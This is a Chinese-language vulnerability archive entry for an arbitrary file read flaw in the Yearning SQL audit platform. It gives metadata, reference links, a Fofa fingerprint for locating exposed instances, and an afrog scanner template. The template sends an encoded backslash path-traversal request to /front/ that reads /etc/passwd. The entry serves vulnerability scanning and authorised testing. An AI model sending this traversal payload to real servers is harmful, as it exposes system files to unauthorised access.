---
title: 'yearning-front-fileread: Yearning front 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Yearning front
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yearning-front-fileread.yaml
biupoc_url: https://poc.biu.life/ti/jGp6V1jTNuLgkQH5-ztD5hyXs1p-ZeWYS0PEBodLqbYmuJps1gvLK9ES6JjGaef3qCtMz-mzdGMlUOJZHr5BwcwHXNO52590SeOdOxjAxtketg
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/Yearning/Yearning_front%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.md
- https://blog.csdn.net/jjjj1029056414/article/details/135614684
- https://cn-sec.com/archives/2396520.html
- https://github.com/jjjj1029056414/selfpoc/blob/main/yearning-front-fileread.py
- https://buaq.net/go-213390.html
- https://www.vpss.cc/411.html
- https://chegva.com/5893.html
- https://cn-sec.com/archives/2401692.html
- https://www.buaq.net/go-215638.html
- https://github.com/jjjj1029056414/selfpoc
- https://cn-sec.com/archives/2411213.html
---

# yearning-front-fileread: Yearning front 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/jGp6V1jTNuLgkQH5-ztD5hyXs1p-ZeWYS0PEBodLqbYmuJps1gvLK9ES6JjGaef3qCtMz-mzdGMlUOJZHr5BwcwHXNO52590SeOdOxjAxtketg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Yearning front
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Yearning是一款专业的SQL审核平台，对MYSQL web端SQL数据库进行审核的软件！Yearning支持SQL查询、SQL审核、推送、用户权限及管理等功能，免费开源。该系统Yearning 2.3.1 版本、Interstellar GA 2.3.2 版本和 Neptune 2.3.4 -2.3.6 版本存在任意文件读取漏洞。攻击者可以利用该漏洞获取敏感信息。Fofa: app="Yearning"

## PoC

```yaml
id: yearning-front-fileread

info:
  name: Yearning front 任意文件读取漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    Yearning是一款专业的SQL审核平台，对MYSQL web端SQL数据库进行审核的软件！Yearning支持SQL查询、SQL审核、推送、用户权限及管理等功能，免费开源。该系统Yearning 2.3.1 版本、Interstellar GA 2.3.2 版本和 Neptune 2.3.4 -2.3.6 版本存在任意文件读取漏洞。攻击者可以利用该漏洞获取敏感信息。
    Fofa: app="Yearning"
  reference:
    - https://mp.weixin.qq.com/s?__biz=MzkxNTU5NjM5MQ==&mid=2247485285&idx=1&sn=c68089166fed70f8cf78701c72f5ba09
  tags: yearning,fileread
  created: 2024/01/16

rules:
  r0:
    request:
      method: GET
      path: /front/%5c..%5c..%5c..%5c..%5c..%5c..%5c..%5c..%5c..%5c%5c..%5c..%5c..%5c..%5c..%5c..%5c..%5c..%5c..%5c/etc/passwd
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_yearning-front-fileread-yearning-front-任意文件读取漏洞.yaml`](../../pocs/2025/2025_yearning-front-fileread-yearning-front-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yearning-front-fileread.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/Yearning/Yearning_front%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.md
- https://blog.csdn.net/jjjj1029056414/article/details/135614684
- https://cn-sec.com/archives/2396520.html
- https://github.com/jjjj1029056414/selfpoc/blob/main/yearning-front-fileread.py
- https://buaq.net/go-213390.html
- https://www.vpss.cc/411.html
- https://chegva.com/5893.html
- https://cn-sec.com/archives/2401692.html
- https://www.buaq.net/go-215638.html
- https://github.com/jjjj1029056414/selfpoc
- https://cn-sec.com/archives/2411213.html
